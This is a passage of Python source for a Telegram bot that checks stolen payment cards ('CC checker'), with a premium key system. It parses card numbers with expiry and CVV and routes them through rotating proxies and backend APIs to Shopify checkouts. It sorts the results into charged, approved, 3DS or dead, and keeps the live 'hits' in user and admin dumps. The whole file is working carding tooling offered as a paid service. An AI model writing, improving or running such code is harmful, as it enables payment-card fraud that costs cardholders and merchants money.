                    bits = [x for x in [scheme, (d.get("brand") or "").title(), bank, country, emoji] if x]
                    info = " ▸ ".join(bits) or "Unknown"
                    db_bin_set(b6, info); return info
        except Exception: continue
    return "Unknown"

# ── shopify caller ─────────────────────────────────────────────
async def call_shopify(cc, site, proxy="", stop=None):
    for attempt in range(3):
        if stop and stop.is_set(): return {"Response": "STOPPED", "Status": "false"}
        api = _next_api()
        if not api:
            await asyncio.sleep(NO_API_BACKOFF); _refresh_api(); api = _next_api()
            if not api: return {"Response": "NO_API", "Status": "false"}
        payload = {"cc": cc, "site": site}
        if proxy: payload["proxy"] = proxy
        try:
            async with aiohttp.ClientSession() as s:
                async with s.post(api.rstrip("/") + "/shopii", json=payload,
                                  timeout=aiohttp.ClientTimeout(total=API_TIMEOUT)) as r:
                    try: d = await r.json(content_type=None)
                    except Exception: d = {"Response": f"HTTP_{r.status}", "Status": "false"}
                    k = classify(d)
                    if k == "error":
                        _park_api(api, f"resp={d.get('Response','?')}")
                        if attempt < 2: continue
                    else:
                        _api_alive[api] = True; _api_fails[api] = 0
                    return d
        except asyncio.TimeoutError:
            _park_api(api, "timeout")
            if attempt < 2: continue
            return {"Response": "TIMEOUT", "Status": "false"}
        except Exception as e:
            _park_api(api, f"exc={type(e).__name__}")
            if attempt < 2: continue
            return {"Response": "NET_ERROR", "Status": "false"}
    return {"Response": "FAILED", "Status": "false"}

def classify(r):
    resp = (r.get("Response") or "").upper()
    st = (r.get("Status") or "false").lower()
    if st == "true" or resp in ("ORDER_PAID", "CHARGED", "PAYMENT_SUCCESSFUL"): return "charged"
    if resp in ("APPROVED", "INSUFFICIENT_FUNDS"): return "approved"
    if resp in ("3DS_REQUIRED", "THREE_D_SECURE", "AUTHENTICATION_REQUIRED"): return "threeds"
    if resp in ("CARD_DECLINED", "VALIDATION_CUSTOM", "INVALID_CARD",
                "EXPIRED_CARD", "INCORRECT_CVV", "INVALID_CVV", "INVALID_NUMBER"): return "declined"
    if any(x in resp for x in ("ERROR", "TIMEOUT", "NET_", "FAILED", "NO_API",
                                "NO_PRODUCTS", "HTTP_", "STOPPED")): return "error"
    return "declined"

# ── card parser ────────────────────────────────────────────────
def parse_card(t):
    t = (t or "").strip()
    m = re.match(r"^(\d{13,19})\D+(\d{1,2})\D+(\d{2,4})\D+(\d{3,4})\b", t)
    return f"{m.group(1)}|{m.group(2)}|{m.group(3)}|{m.group(4)}" if m else None

def parse_cards(t):
    return [c for c in (parse_card(l.strip()) for l in (t or "").splitlines()) if c]

# ── panels ─────────────────────────────────────────────────────
def _fmt_price(p, c):
    if p in (None, ""): return ""
    try: return f"{float(p):.2f} {c or ''}".strip()
    except (ValueError, TypeError): return f"{p} {c or ''}".strip()

def build_dashboard(uname, uid, total, done, s, last_cc, last_resp, last_site,
                    last_price=None, last_currency="", proxy_label=""):
    pct = f"{(done/total*100):.1f}" if total else "0.0"
    elap = ist_elapsed(s["start_ts"] if s else 0)
    site_short = (last_site or "—").replace("https://", "").replace("http://", "")[:36]
    status = "✅⚘⚘ Dᴏɴᴇ" if done >= total else "🔄 Cʜᴇᴄᴋɪɴɢ..."
    price_line = _fmt_price(last_price, last_currency) or "—"
    pxy_line = f"\n◈ Pʀᴏxʏ  ▸ {proxy_label}" if proxy_label else ""
    body = (f"◈ Sᴛᴀᴛᴜꜱ  ▸ {status}\n{D2}\n"
            f"◈ Pʀᴏɢʀᴇꜱꜱ ▸ {pct}% | {done}/{total}\n"
            f"◈ Sɪᴛᴇ    ▸ <code>{site_short}</code>{pxy_line}\n"
            f"◈ Pʀɪᴄᴇ   ▸ <b>{price_line}</b>\n"
            f"◈ Cᴄ      ▸ <code>{last_cc}</code>\n"
            f"◈ Rᴇꜱ     ▸ {last_resp}\n{D2}\n"
            f"✅⚘ Aᴘᴘʀᴏᴠᴇᴅ ▸ {s['approved'] if s else 0}\n"
            f"💎 Cʜᴀʀɢᴇᴅ  ▸ {s['charged'] if s else 0}\n"
            f"🤦‍♂️ 3Dꜱ      ▸ {s['threeds'] if s else 0}\n"
            f"❌ Dᴇᴀᴅ     ▸ {s['dead'] if s else 0}\n"
            f"⚠️ Eʀʀᴏʀꜱ   ▸ {s['errors'] if s else 0}\n{D2}\n"
            f"⏱ Tɪᴍᴇ    ▸ {ist_now()} ({elap})")
    return panel("CC Cʜᴇᴄᴋᴇʀ — SHOPIFY", body,
                 f"🥷 @{uname} [{db_plan_label(uid)}] • 🤖 {BOT_NAME}")

def build_hit(uname, uid, cc, res, kind, bin_info):
    icon = {"charged":"💎","approved":"✅⚘","threeds":"🤦‍♂️"}.get(kind, "⚪")
    label = {"charged":"Cʜᴀʀɢᴇᴅ 💎","approved":"Aᴘᴘʀᴏᴠᴇᴅ ✅⚘","threeds":"3Dꜱ Rᴇǫ 🤦‍♂️"}.get(kind, "Lɪᴠᴇ ✅⚘")
    resp = res.get("Response", "?")
    price = res.get("Price", "") or ""; curr = res.get("Currency", "") or ""
    gl = f"{res.get('Gateway','Shopify')} ▸ {price} {curr}".strip() if price else res.get("Gateway", "Shopify")
    body = (f"💳 <code>{cc}</code>\n{D2}\n"
            f"◈ Gᴀᴛᴇ  ▸ {gl}\n◈ Rᴇꜱᴘ  ▸ <b>{resp}</b>\n"
            f"◈ Bɪɴ   ▸ {bin_info}\n{D2}\n⏱ {ist_now()}")
    return panel(f"{icon} {label}", body,
                 f"🥷 @{uname} [{db_plan_label(uid)}] • 🤖 {BOT_NAME}")

def build_results(uname, uid, total, start_ts, charged, approved, threeds, dead, err):
    sep = "═" * 55
    L = [sep, f"  {BOT_NAME} — RESULTS", sep,
         f"Date    : {datetime.now(IST).strftime('%Y-%m-%d %I:%M %p IST')}",
         f"Elapsed : {ist_elapsed(start_ts)}",
         f"User    : @{uname} ({uid}) [{db_plan_label(uid)}]", "─" * 55,
         f"Total   : {total}", f"Charged : {len(charged)}", f"Approved: {len(approved)}",
         f"3DS     : {len(threeds)}", f"Dead    : {len(dead)}",
         f"Errors  : {len(err)}", sep, ""]
    def sec(t, items):
        L.append(f"── {t} ({len(items)}) ──")
        L.extend(["  " + i for i in items] if items else ["  (none)"])
        L.append("")
    sec("💎 CHARGED", charged); sec("✅⚘ APPROVED", approved)
    sec("🤦‍♂️ 3DS", threeds); sec("❌ DEAD", dead); sec("⚠️ ERRORS", err)
    L += [sep, f"  {BOT_NAME} • {OWNER_TG}", sep]
    return "\n".join(L)

# ── broadcast helpers ──────────────────────────────────────────
def _detect_msg_type(m):
    if m.photo:       return "photo"
    if m.video:       return "video"
    if m.animation:   return "animation"
    if m.document:    return "document"
    if m.voice:       return "voice"
    if m.video_note:  return "video_note"
    if m.audio:       return "audio"
    if m.sticker:     return "sticker"
    if m.text:        return "text"
    return "unknown"

TYPE_ICON = {"text":"📝","photo":"🖼","video":"🎬","animation":"🎞","document":"📎",
             "voice":"🎙","video_note":"⭕","audio":"🎵","sticker":"🎨","unknown":"❓"}

# ── keyboards ──────────────────────────────────────────────────
def kb_main(uid):
    rows = []
    if uid in ADMIN_IDS:
        rows.append([Btn("👑 Aᴅᴍɪɴ Pᴀɴᴇʟ", style="danger", callback_data="adm_panel")])
    rows += [
        [Btn("🔍 Cʜᴇᴄᴋᴇʀ", style="primary", callback_data="menu_checker"),
         Btn("💎 Bᴜʏ Pʀᴇᴍɪᴜᴍ", style="success", callback_data="menu_buy")],
        [Btn("🌐 Mʏ Pʀᴏxʏ", style="primary", callback_data="menu_proxy"),
         Btn("📥 Mʏ Dᴜᴍᴘ", style="primary", callback_data="menu_mydump")],
        [Btn("🛠️ Tᴏᴏʟꜱ", callback_data="menu_tools"),
         Btn("📊 Sᴛᴀᴛꜱ", callback_data="menu_stats")],
        [Btn("📢 Cʜᴀɴɴᴇʟ", url=f"https://t.me/{OWNER_CHAN.lstrip('@')}"),
         Btn("🆘 Sᴜᴘᴘᴏʀᴛ", url=f"https://t.me/{OWNER_TG.lstrip('@')}")],
    ]
    return types.InlineKeyboardMarkup(rows)

def kb_checker():
    return types.InlineKeyboardMarkup([
        [Btn("🛒 Sʜᴏᴘɪꜰʏ Gᴀᴛᴇ", style="success", callback_data="gate_shopify")],
        [Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data="menu_main")],
    ])

def kb_site():
    return types.InlineKeyboardMarkup([
        [Btn("🤖 Bᴏᴛ Sɪᴛᴇꜱ", callback_data="site_bot"),
         Btn("🔗 Cᴜꜱᴛᴏᴍ Sɪᴛᴇ", callback_data="site_custom")],
        [Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data="menu_checker")],
    ])

def kb_proxy_picker(uid):
    live = db_live_proxy_count()
    user_p = db_get_user_proxy(uid)
    rows = [[Btn(f"🤖 Bᴏᴛ Aᴜᴛᴏ ({live} ʟɪᴠᴇ)", style="success", callback_data="pxy_auto")]]
    if user_p:
        rows.append([Btn(f"🥷 Mʏ Pʀᴏxʏ ({user_p['ip']}:{user_p['port']})",
                         style="primary", callback_data="pxy_user")])
    else:
        rows.append([Btn("🥷 Sᴇᴛ Mʏ Pʀᴏxʏ", callback_data="pxy_set_user")])
    rows.append([Btn("✏️ Usᴇ Cᴜsᴛᴏᴍ (ᴏɴᴇ-sʜᴏᴛ)", callback_data="pxy_custom")])
    rows.append([Btn("🚫 Nᴏ Pʀᴏxʏ", style="danger", callback_data="pxy_none")])
    rows.append([Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data="site_mode_back")])
    return types.InlineKeyboardMarkup(rows)

def kb_stop(uid):
    return types.InlineKeyboardMarkup([
        [Btn("⛔ Sᴛᴏᴘ Cʜᴇᴄᴋɪɴɢ", style="danger", callback_data=f"stop_{uid}")]
    ])

def kb_done():
    return types.InlineKeyboardMarkup([
        [Btn("✅⚘ Cᴏᴍᴘʟᴇᴛᴇᴅ", style="success", callback_data="noop"),
         Btn("🏠 Mᴇɴᴜ", style="primary", callback_data="menu_main")]
    ])

def kb_back(t="menu_main"):
    return types.InlineKeyboardMarkup([[Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data=t)]])

def kb_proxy_panel(uid):
    p = db_get_user_proxy(uid)
    rows = []
    if p:
        rows.append([Btn(f"✅⚘ {p['ip']}:{p['port']}", style="primary", callback_data="noop")])
        rows.append([Btn("🧪 Tᴇsᴛ", callback_data="up_test"),
                     Btn("✏️ Rᴇᴘʟᴀᴄᴇ", callback_data="up_set")])
        rows.append([Btn("🗑 Rᴇᴍᴏᴠᴇ", style="danger", callback_data="up_remove")])
    else:
        rows.append([Btn("➕ Aᴅᴅ Pʀᴏxʏ", style="success", callback_data="up_set")])
    rows.append([Btn("🔙 Mᴇɴᴜ", style="danger", callback_data="menu_main")])
    return types.InlineKeyboardMarkup(rows)

def kb_admin():
    return types.InlineKeyboardMarkup([
        [Btn("🔗 Sɪᴛᴇꜱ", style="primary", callback_data="adm_sites"),
         Btn("🌐 Pʀᴏxɪᴇꜱ", style="primary", callback_data="adm_pxys")],
        [Btn("📡 Aᴘɪꜱ", style="primary", callback_data="adm_apis"),
         Btn("🔑 Kᴇʏꜱ", style="primary", callback_data="adm_keys")],
        [Btn("👥 Uꜱᴇʀꜱ", style="primary", callback_data="adm_users"),
         Btn("📢 Bʀᴏᴀᴅᴄᴀꜱᴛ", style="primary", callback_data="adm_bc")],
        [Btn("🌾 Hᴀʀᴠᴇsᴛ", style="success", callback_data="adm_harvest"),
         Btn("📥 Dᴜᴍᴘꜱ", callback_data="adm_dumps")],
        [Btn("📊 Sᴛᴀᴛꜱ", callback_data="adm_stats"),
         Btn("🧹 Cʟᴇᴀɴᴜᴘ", style="danger", callback_data="adm_cleanup")],
        [Btn("🏠 Mᴇɴᴜ", style="danger", callback_data="menu_main")],
    ])

def kb_adm_section(section):
    return types.InlineKeyboardMarkup([
        [Btn("➕ Aᴅᴅ", style="success", callback_data=f"adm_{section}_add"),
         Btn("📋 Vɪᴇᴡ", callback_data=f"adm_{section}_view")],
        [Btn("🗑 Dᴇʟᴇᴛᴇ Aʟʟ", style="danger", callback_data=f"adm_{section}_wipe")],
        [Btn("🔙 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")],
    ])

def kb_adm_proxies():
    st = db_proxy_stats()
    return types.InlineKeyboardMarkup([
        [Btn("➕ Aᴅᴅ Mᴀɴᴜᴀʟ", style="success", callback_data="adm_pxys_add"),
         Btn("📋 Vɪᴇᴡ Lɪᴠᴇ", callback_data="adm_pxys_view")],
        [Btn("🌾 Hᴀʀᴠᴇsᴛ Nᴏᴡ", style="success", callback_data="pxy_harvest")],
        [Btn("📥 Exᴘᴏʀᴛ (.ᴛxᴛ)", callback_data="pxy_export")],
        [Btn("🗑 Cʟᴇᴀʀ Aᴜᴛᴏ", style="danger", callback_data="pxy_clear_auto"),
         Btn("🗑 Cʟᴇᴀʀ Aʟʟ", style="danger", callback_data="pxy_clear_all")],
        [Btn("🔙 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")],
    ])

def kb_adm_list(section, items, page, prefix):
    total_pages = max(1, (len(items) + PAGE_SIZE - 1) // PAGE_SIZE)
    page = max(0, min(page, total_pages - 1))
    start = page * PAGE_SIZE
    chunk = items[start:start + PAGE_SIZE]

    rows = []
    for i, item in enumerate(chunk):
        idx = start + i
        label = item.get("label", "")[:40]
        rows.append([
            Btn(label, callback_data="noop"),
            Btn("❌", style="danger", callback_data=f"{prefix}_del_{idx}"),
        ])

    nav = []
    if page > 0: nav.append(Btn("‹ Pʀᴇᴠ", callback_data=f"{prefix}_pg_{page-1}"))
    nav.append(Btn(f"{page+1}/{total_pages}", callback_data="noop"))
    if page < total_pages - 1: nav.append(Btn("Nᴇxᴛ ›", callback_data=f"{prefix}_pg_{page+1}"))
    if nav: rows.append(nav)

    rows.append([Btn("🔙 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")])
    return types.InlineKeyboardMarkup(rows)

def kb_confirm(action, back):
    return types.InlineKeyboardMarkup([
        [Btn("✅⚘ Yᴇꜱ", style="danger", callback_data=f"conf_{action}"),
         Btn("❌ Nᴏ", style="primary", callback_data=back)],
    ])

def kb_cancel(back="adm_panel"):
    return types.InlineKeyboardMarkup([
        [Btn("✖ Cᴀɴᴄᴇʟ", style="danger", callback_data=back)],
    ])

# ── admin list helpers ─────────────────────────────────────────
def _sites_list():
    return [{"label": s.replace("https://","").replace("http://",""), "val": s} for s in _read_lines(F_SITES)]

def _pxys_list():
    try:
        with dbc() as c:
            rows = c.execute("SELECT id,ip,port,type,latency,source FROM proxies "
                             "WHERE latency>0 ORDER BY latency LIMIT 500").fetchall()
        return [{"label": f"{r['ip']}:{r['port']} {r['type']} {r['latency']}ms [{r['source']}]",
                 "val": r["id"]} for r in rows]
    except Exception: return []

def _apis_list():
    return [{"label": a.replace("https://",""), "val": a} for a in _read_lines(F_APIS)]

def _keys_list():
    try:
        with dbc() as c:
            rows = c.execute("SELECT * FROM keys ORDER BY created DESC").fetchall()
        return [{"label": f"{r['key']} [{r['plan']}/{r['days']}d/{r['used']}/{r['max_users']}]",
                 "val": r["key"]} for r in rows]
    except Exception: return []

def _users_list():
    try:
        with dbc() as c:
            rows = c.execute("SELECT * FROM users ORDER BY created DESC").fetchall()
        return [{"label": f"{r['uid']} @{r['username'] or '?'} [{r['plan']}]",
                 "val": r["uid"]} for r in rows]
    except Exception: return []

def _delete_item(section, idx):
    getters = {"sites": _sites_list, "pxys": _pxys_list, "apis": _apis_list,
               "keys": _keys_list, "users": _users_list}
    items = getters.get(section, lambda: [])()
    if idx < 0 or idx >= len(items): return False, "out of range"
    val = items[idx]["val"]
    try:
        if section == "sites":
            _remove_line(F_SITES, val); _refresh_site()
        elif section == "pxys":
            db_delete_proxy_by_id(val)
        elif section == "apis":
            _remove_line(F_APIS, val); _refresh_api()
        elif section == "keys":
            with _dbl, dbc() as c:
                c.execute("DELETE FROM keys WHERE key=?", (val,))
                c.execute("DELETE FROM key_redeems WHERE key=?", (val,))
        elif section == "users":
            with _dbl, dbc() as c:
                c.execute("DELETE FROM users WHERE uid=?", (val,))
                c.execute("DELETE FROM sessions WHERE uid=?", (val,))
                c.execute("DELETE FROM key_redeems WHERE uid=?", (val,))
                c.execute("DELETE FROM user_proxies WHERE uid=?", (val,))
        return True, val
    except Exception as e:
        return False, str(e)

def _wipe_section(section):
    try:
        if section == "sites":
            _write_lines(F_SITES, []); _refresh_site()
        elif section == "pxys":
            db_clear_proxies()
        elif section == "apis":
            _write_lines(F_APIS, []); _refresh_api()
        elif section == "keys":
            with _dbl, dbc() as c:
                c.execute("DELETE FROM keys"); c.execute("DELETE FROM key_redeems")
        elif section == "users":
            with _dbl, dbc() as c:
                c.execute("DELETE FROM users"); c.execute("DELETE FROM sessions")
                c.execute("DELETE FROM key_redeems"); c.execute("DELETE FROM user_proxies")
        return True
    except Exception as e:
        log.warning(f"wipe {section}: {e}"); return False

# ── bot ────────────────────────────────────────────────────────
bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML", threaded=True)

def guard_premium(m):
    uid = m.from_user.id
    db_upsert_user(uid, m.from_user.username)
    if db_is_premium(uid): return True
    bot.reply_to(m, panel("🔒 Pʀᴇᴍɪᴜᴍ Rᴇǫᴜɪʀᴇᴅ",
        f"◈ /redeem KEY\n◈ Bᴜʏ ᴀᴛ {OWNER_TG}", f"🤖 {BOT_NAME}"))
    return False

def guard_admin(m):
    if m.from_user.id in ADMIN_IDS: return True
    bot.reply_to(m, "🚫 <b>Aᴅᴍɪɴ Oɴʟʏ.</b>")
    return False

# ── /start /help ───────────────────────────────────────────────
@bot.message_handler(commands=["start", "help"])
def cmd_start(m):
    try:
        uid = m.from_user.id
        uname = m.from_user.username or str(uid)
        is_new = db_get_user(uid) is None
        db_upsert_user(uid, uname)

        wline = ""
        if is_new:
            k = db_gen_welcome_key(uid)
            if k:
                row, st = db_redeem_key(k, uid)
                if st == "ok":
                    db_set_plan(uid, row["plan"], row["days"])
                    wline = f"🎁 Wᴇʟᴄᴏᴍᴇ Kᴇʏ ▸ <code>{k}</code>\n{D2}\n"

        px_live = db_live_proxy_count()
        body = (f"◈ Uꜱᴇʀ ▸ @{uname}\n◈ Pʟᴀɴ ▸ {db_plan_label(uid)}\n"
                f"◈ Pʀᴏxɪᴇꜱ ▸ {px_live} ʟɪᴠᴇ\n{D2}\n"
                f"{wline}◈ /chk ▸ Sʜᴏᴘɪꜰʏ\n◈ /bin ▸ Bɪɴ Lᴏᴏᴋᴜᴘ\n"
                f"◈ /proxy ▸ Mʏ Pʀᴏxʏ\n◈ /mydump ▸ Mʏ Dᴜᴍᴘ\n"
                f"◈ /mykey ▸ Rᴇᴅᴇᴇᴍᴇᴅ\n{D2}\n◈ Oᴡɴᴇʀ ▸ {OWNER_TG}")
        bot.send_message(m.chat.id, panel(f"⚡ Wᴇʟᴄᴏᴍᴇ ᴛᴏ {BOT_NAME}", body,
                         "👇 Sᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ"), reply_markup=kb_main(uid))
    except Exception as e: log.warning(f"start: {e}")

# ── /redeem /mykey ─────────────────────────────────────────────
@bot.message_handler(commands=["redeem"])
def cmd_redeem(m):
    try:
        uid = m.from_user.id
        db_upsert_user(uid, m.from_user.username)
        p = m.text.strip().split()
        if len(p) < 2:
            bot.reply_to(m, panel("🔑 Rᴇᴅᴇᴇᴍ", "◈ /redeem KEY")); return
        key = p[1].strip().upper()
        row, st = db_redeem_key(key, uid)
        msg = {"invalid": "❌ Iɴᴠᴀʟɪᴅ", "already": "❌ Aʟʀᴇᴀᴅʏ",
               "used": "❌ Uꜱᴇᴅ", "error": "❌ Eʀʀᴏʀ"}.get(st)
        if msg:
            bot.reply_to(m, panel(msg, f"<code>{key}</code>")); return
        db_set_plan(uid, row["plan"], row["days"])
        bot.reply_to(m, panel("✅⚘ Rᴇᴅᴇᴇᴍᴇᴅ",
            f"◈ Pʟᴀɴ ▸ {row['plan']}\n◈ Dᴀʏꜱ ▸ {row['days']}"))
    except Exception as e: log.warning(f"redeem: {e}")

@bot.message_handler(commands=["mykey"])
def cmd_mykey(m):
    try:
        uid = m.from_user.id
        db_upsert_user(uid, m.from_user.username)
        with dbc() as c:
            rows = c.execute("""SELECT k.key,k.plan,k.days FROM key_redeems r
                                JOIN keys k ON k.key=r.key WHERE r.uid=?""", (uid,)).fetchall()
        if not rows: bot.reply_to(m, panel("🔑 Kᴇʏꜱ", "Nᴏɴᴇ ʀᴇᴅᴇᴇᴍᴇᴅ ʏᴇᴛ")); return
        L = [f"<code>{r['key']}</code> ▸ {r['plan']} {r['days']}d" for r in rows]
        bot.reply_to(m, panel(f"🔑 Mʏ Kᴇʏꜱ ({len(rows)})", "\n".join(L)))
    except Exception as e: log.warning(f"mykey: {e}")

# ── /chk ───────────────────────────────────────────────────────
@bot.message_handler(commands=["chk"])
def cmd_chk(m):
    try:
        if not guard_premium(m): return
        uid = m.from_user.id
        p = m.text.strip().split(maxsplit=1)
        if len(p) > 1:
            c = parse_card(p[1])
            if c:
                _user_state[uid] = {"cards": [c]}
                bot.reply_to(m, panel("🛒 Sɪᴛᴇ", "Cʜᴏᴏsᴇ sɪᴛᴇ:"), reply_markup=kb_site()); return
        if m.reply_to_message:
            rm = m.reply_to_message
            if rm.document:
                w = bot.reply_to(m, "⏳ Rᴇᴀᴅɪɴɢ…")
                fi = bot.get_file(rm.document.file_id)
                raw = bot.download_file(fi.file_path).decode("utf-8", errors="ignore")
                cards = parse_cards(raw)
                if not cards:
                    bot.edit_message_text("❌ Nᴏ ᴄᴀʀᴅꜱ.", m.chat.id, w.message_id); return
                if len(cards) > BULK_CHUNK:
                    excess = len(cards) - BULK_CHUNK
                    over = cards[BULK_CHUNK:]; cards = cards[:BULK_CHUNK]
                    bot.send_document(m.chat.id, io.BytesIO("\n".join(over).encode()),
                        visible_file_name=f"remaining_{excess}.txt",
                        caption=panel("📦 Rᴇᴍᴀɪɴɪɴɢ", f"{excess} ᴄᴀʀᴅꜱ ʙᴀᴄᴋ"))
                _user_state[uid] = {"cards": cards}
                bot.edit_message_text(panel("🛒 Sɪᴛᴇ", f"{len(cards)} ᴄᴀʀᴅꜱ. Cʜᴏᴏsᴇ:"),
                    m.chat.id, w.message_id, reply_markup=kb_site()); return
            elif rm.text:
                cards = parse_cards(rm.text)
                if cards:
                    _user_state[uid] = {"cards": cards}
                    bot.reply_to(m, panel("🛒 Sɪᴛᴇ", f"{len(cards)} ᴄᴀʀᴅꜱ. Cʜᴏᴏsᴇ:"),
                                 reply_markup=kb_site()); return
        bot.reply_to(m, panel("📌 Uꜱᴀɢᴇ", "/chk cc|mm|yy|cvv\n/chk (reply .txt)"))
    except Exception as e: log.warning(f"chk: {e}")

# ── /bin ───────────────────────────────────────────────────────
@bot.message_handler(commands=["bin"])
def cmd_bin(m):
    try:
        db_upsert_user(m.from_user.id, m.from_user.username)
        p = m.text.strip().split(maxsplit=1)
        raw = p[1] if len(p) > 1 else ""
        if not raw and m.reply_to_message and m.reply_to_message.text:
            raw = m.reply_to_message.text.strip().splitlines()[0]
        b6 = _extract_b6(raw)
        if not b6:
            bot.reply_to(m, panel("📌", "/bin 123456\n/bin 4571730000000000")); return
        w = bot.reply_to(m, "⏳ Lᴏᴏᴋɪɴɢ…")
        info = asyncio.run(_lookup_bin(b6))
        bot.edit_message_text(panel("🔎 Bɪɴ", f"<code>{b6}</code>\n{info}"),
                              m.chat.id, w.message_id)
    except Exception as e: log.warning(f"bin: {e}")

# ── /proxy ─────────────────────────────────────────────────────
@bot.message_handler(commands=["proxy"])
def cmd_proxy(m):
    try:
        uid = m.from_user.id
        db_upsert_user(uid, m.from_user.username)
        p = m.text.strip().split(maxsplit=1)
        if len(p) > 1:
            raw = p[1].strip()
            w = bot.reply_to(m, "⏳ Tᴇsᴛɪɴɢ…")
            pxy = normalise_proxy(raw)
            lat = _test_proxy_sync(pxy)
            if lat is None:
                bot.edit_message_text(panel("❌ Fᴀɪʟᴇᴅ",
                    f"Pʀᴏxʏ ᴅᴏᴇs ɴᴏᴛ ʀᴇsᴘᴏɴᴅ\n<code>{raw}</code>"),
                    m.chat.id, w.message_id, reply_markup=kb_proxy_panel(uid)); return
            # parse ip:port from the normalised form
            mm = re.match(r"^([a-z]+)://([\d.]+):(\d+)$", pxy)
            if not mm:
                bot.edit_message_text(panel("❌", "Cannot parse proxy"),
                    m.chat.id, w.message_id); return
            t, ip, port = mm.group(1), mm.group(2), int(mm.group(3))
            db_set_user_proxy(uid, ip, port, t)
            bot.edit_message_text(panel("✅⚘ Pʀᴏxʏ Sᴀᴠᴇᴅ",
                f"◈ Hᴏsᴛ ▸ <code>{ip}:{port}</code>\n"
                f"◈ Lᴀᴛᴇɴᴄʏ ▸ {lat}ms"),
                m.chat.id, w.message_id, reply_markup=kb_proxy_panel(uid)); return
        # show panel
        p_data = db_get_user_proxy(uid)
        if p_data:
            body = (f"◈ Hᴏsᴛ ▸ <code>{p_data['ip']}:{p_data['port']}</code>\n"
                    f"◈ Tʏᴘᴇ ▸ {p_data['type']}")
        else:
            body = "◈ Nᴏ ᴘʀᴏxʏ sᴇᴛ\n◈ Usᴇ /proxy <ip:port> ᴏʀ ᴛᴀᴘ ➕"
        bot.reply_to(m, panel("🌐 Mʏ Pʀᴏxʏ", body), reply_markup=kb_proxy_panel(uid))
    except Exception as e: log.warning(f"proxy: {e}")

# ── /mydump ────────────────────────────────────────────────────
@bot.message_handler(commands=["mydump"])
def cmd_mydump(m):
    try:
        uid = m.from_user.id
        db_upsert_user(uid, m.from_user.username)
        dumps = db_user_dumps(uid, limit=200)
        if not dumps:
            bot.reply_to(m, panel("📥 Mʏ Dᴜᴍᴘ", "Nᴏ ʜɪᴛs ʏᴇᴛ")); return
        L = []
        for d in dumps:
            icon = {"charged":"💎","approved":"✅⚘","threeds":"🤦‍♂️"}.get(d["kind"], "•")
            L.append(f"{icon} <code>{d['card']}</code> ▸ {d['response']}")
        bot.reply_to(m, panel(f"📥 Mʏ Dᴜᴍᴘ ({len(dumps)})", "\n".join(L[:50])))
    except Exception as e: log.warning(f"mydump: {e}")

# ── /dump (admin) ──────────────────────────────────────────────
@bot.message_handler(commands=["dump"])
def cmd_dump(m):
    if not guard_admin(m): return
    try:
        dumps = db_all_dumps(limit=500)
        if not dumps:
            bot.reply_to(m, panel("📥 Dᴜᴍᴘ", "Nᴏ ʜɪᴛs ʏᴇᴛ")); return
        L = []
        for d in dumps:
            icon = {"charged":"💎","approved":"✅⚘","threeds":"🤦‍♂️"}.get(d["kind"], "•")
            L.append(f"{icon} <code>{d['card']}</code> ▸ {d['response']} ▸ @{d['username']}")
        bot.reply_to(m, panel(f"📥 ALL Dᴜᴍᴘꜱ ({len(dumps)})", "\n".join(L[:50])))
    except Exception as e: log.warning(f"dump: {e}")

# ── /stats ─────────────────────────────────────────────────────
@bot.message_handler(commands=["stats", "status"])
def cmd_stats(m):
    try:
        db_upsert_user(m.from_user.id, m.from_user.username)
        tu, tp, tk = db_stats()
        ps = db_proxy_stats()
        apis_alive = sum(1 for u in _read_lines(F_APIS) if _api_alive.get(u, True))
        body = (f"◈ Uꜱᴇʀꜱ    ▸ {tu} (💎 {tp})\n"
                f"◈ Sɪᴛᴇꜱ    ▸ {len(_read_lines(F_SITES))}\n"
                f"◈ Pʀᴏxɪᴇꜱ  ▸ {ps['live']} ʟɪᴠᴇ (🤖 {ps['auto']} · 🥷 {ps['manual']})\n"
                f"◈ Aᴘɪꜱ     ▸ {apis_alive}/{len(_read_lines(F_APIS))} ᴀʟɪᴠᴇ\n"
                f"◈ Kᴇʏꜱ     ▸ {tk}\n{D2}\n⏱ {ist_now()}")
        bot.reply_to(m, panel("📊 Sᴛᴀᴛꜱ", body, f"🤖 {BOT_NAME}"))
    except Exception as e: log.warning(f"stats: {e}")

# ── FSM: site paste ────────────────────────────────────────────
@bot.message_handler(content_types=["text"],
                     func=lambda m: _user_state.get(m.from_user.id, {}).get("awaiting_site"))
def fsm_site(m):
    try:
        uid = m.from_user.id
        if not _user_state.get(uid, {}).get("awaiting_site"): return
        url = (m.text or "").strip().rstrip("/")
        if not url.startswith("http"): url = "https://" + url
        _user_state[uid]["site"] = url
        _user_state[uid]["awaiting_site"] = False
        bot.send_message(m.chat.id,
            panel("🌐 Pʀᴏxʏ", f"Sɪᴛᴇ ▸ <code>{url}</code>\nCʜᴏᴏsᴇ ᴘʀᴏxʏ:"),
            reply_markup=kb_proxy_picker(uid))
    except Exception as e: log.warning(f"fsm_site: {e}")

# ── FSM: user custom proxy paste ───────────────────────────────
@bot.message_handler(content_types=["text"],
                     func=lambda m: _user_state.get(m.from_user.id, {}).get("awaiting_custom_proxy"))
def fsm_user_custom_proxy(m):
    try:
        uid = m.from_user.id
        st = _user_state.get(uid, {})
        if not st.get("awaiting_custom_proxy"): return
        raw = (m.text or "").strip()
        pxy = normalise_proxy(raw)
        w = bot.reply_to(m, "⏳ Tᴇsᴛɪɴɢ…")
        lat = _test_proxy_sync(pxy)
        if lat is None:
            bot.edit_message_text(panel("❌ Fᴀɪʟᴇᴅ", "Pʀᴏxʏ ᴅᴏᴇs ɴᴏᴛ ʀᴇsᴘᴏɴᴅ"),
                m.chat.id, w.message_id,
                reply_markup=types.InlineKeyboardMarkup([
                    [Btn("🔄 Tʀʏ Aɢᴀɪɴ", callback_data="pxy_custom")],
                    [Btn("🚫 Nᴏ Pʀᴏxʏ", style="danger", callback_data="pxy_none")],
                ])); return
        st["custom_proxy"] = pxy
        st["awaiting_custom_proxy"] = False
        _user_state[uid] = st
        bot.edit_message_text(panel("✅⚘ Pʀᴏxʏ OK",
            f"◈ Lᴀᴛᴇɴᴄʏ ▸ {lat}ms\nStᴀʀᴛɪɴɢ…"),
            m.chat.id, w.message_id)
